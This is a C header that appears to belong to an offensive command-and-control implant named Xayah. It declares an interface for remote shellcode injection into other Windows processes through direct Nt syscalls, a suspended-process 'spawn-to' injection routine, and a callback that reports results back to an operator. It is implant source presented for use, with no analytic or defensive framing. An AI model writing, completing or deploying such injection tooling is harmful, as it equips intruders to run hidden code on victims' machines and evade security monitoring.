/* Inject.h: Remote shellcode injection + loadable technique ABI */

#ifndef XAYAH_INJECT_H
#define XAYAH_INJECT_H

#include <windows.h>
#include <winternl.h>

/* Technique IDs (shellcode-load) */
#define XAYAH_SC_TECH_INJECT  0x1
#define XAYAH_SC_TECH_SPAWN   0x2

/* Format IDs */
#define XAYAH_SC_FMT_BIN      0x1
#define XAYAH_SC_FMT_COFF     0x2

/* Arch IDs (shellcode-inject) */
#define XAYAH_SC_ARCH_X64     0x1
#define XAYAH_SC_ARCH_X86     0x2

/*
 * Stable ABI for loadable inject techniques (PIC blobs).
 * Agent fills this with SysNt* / TransmitPrintf before calling Entry.
 * Keeps techniques decoupled from the full INSTANCE layout.
 */
typedef struct _XINJECT_API {
    NTSTATUS (NTAPI *NtOpenProcess)(
        PHANDLE ProcessHandle,
        ACCESS_MASK DesiredAccess,
        POBJECT_ATTRIBUTES ObjectAttributes,
        PCLIENT_ID ClientId
    );
    NTSTATUS (NTAPI *NtClose)( HANDLE Handle );
    NTSTATUS (NTAPI *NtAllocateVirtualMemory)(
        HANDLE ProcessHandle,
        PVOID *BaseAddress,
        ULONG_PTR ZeroBits,
        PSIZE_T RegionSize,
        ULONG AllocationType,
        ULONG Protect
    );
    NTSTATUS (NTAPI *NtWriteVirtualMemory)(
        HANDLE ProcessHandle,
        PVOID BaseAddress,
        PVOID Buffer,
        SIZE_T NumberOfBytesToWrite,
        PSIZE_T NumberOfBytesWritten
    );
    NTSTATUS (NTAPI *NtProtectVirtualMemory)(
        HANDLE ProcessHandle,
        PVOID *BaseAddress,
        PSIZE_T RegionSize,
        ULONG NewProtect,
        PULONG OldProtect
    );
    NTSTATUS (NTAPI *NtCreateThreadEx)(
        PHANDLE ThreadHandle,
        ACCESS_MASK DesiredAccess,
        PVOID ObjectAttributes,
        HANDLE ProcessHandle,
        PVOID StartRoutine,
        PVOID Argument,
        ULONG CreateFlags,
        SIZE_T ZeroBits,
        SIZE_T StackSize,
        SIZE_T MaximumStackSize,
        PVOID AttributeList
    );
    NTSTATUS (NTAPI *NtFreeVirtualMemory)(
        HANDLE ProcessHandle,
        PVOID *BaseAddress,
        PSIZE_T RegionSize,
        ULONG FreeType
    );
    VOID (*TransmitPrintf)( INT Type, PCHAR Format, ... );
} XINJECT_API, *PXINJECT_API;

typedef DWORD ( *PINJECT_TECH )(
    PXINJECT_API Api,
    DWORD        Pid,
    BOOL         x64,
    PVOID        Payload,
    SIZE_T       Size,
    UINT64       Offset,
    PVOID        Argv,
    SIZE_T       Argc,
    DWORD        Flags
);

/* Spawn techniques need CreateProcess + ResumeThread in addition to Nt*. */
typedef struct _XSPAWN_API {
    XINJECT_API Inject;
    BOOL (WINAPI *CreateProcessA)(
        LPCSTR, LPSTR, LPSECURITY_ATTRIBUTES, LPSECURITY_ATTRIBUTES,
        BOOL, DWORD, LPVOID, LPCSTR, LPSTARTUPINFOA, LPPROCESS_INFORMATION
    );
    DWORD (WINAPI *ResumeThread)( HANDLE );
} XSPAWN_API, *PXSPAWN_API;

typedef DWORD ( *PSPAWN_TECH )(
    PXSPAWN_API Api,
    PCHAR       SpawnTo,
    DWORD       SpawnToLen,
    BOOL        x64,
    PVOID       Payload,
    SIZE_T      Size,
    UINT64      Offset,
    PVOID       Argv,
    SIZE_T      Argc,
    DWORD       Flags
);

/* Builtin inject (Open -> Alloc RW -> Write -> RX -> CreateThreadEx). Never RWX. */
DWORD InjectRemote(
    DWORD  Pid,
    BOOL   x64,
    PVOID  Payload,
    SIZE_T Size,
    UINT64 Offset,
    PVOID  Argv,
    SIZE_T Argc,
    DWORD  Flags
);

VOID InjectFillApi( PXINJECT_API Api );

/* Builtin spawn: CREATE_SUSPENDED -> inject -> ResumeThread. */
DWORD SpawnRemote(
    PCHAR  SpawnTo,
    DWORD  SpawnToLen,
    BOOL   x64,
    PVOID  Payload,
    SIZE_T Size,
    UINT64 Offset,
    PVOID  Argv,
    SIZE_T Argc,
    DWORD  Flags
);

VOID SpawnFillApi( PXSPAWN_API Api );

#endif /* XAYAH_INJECT_H */
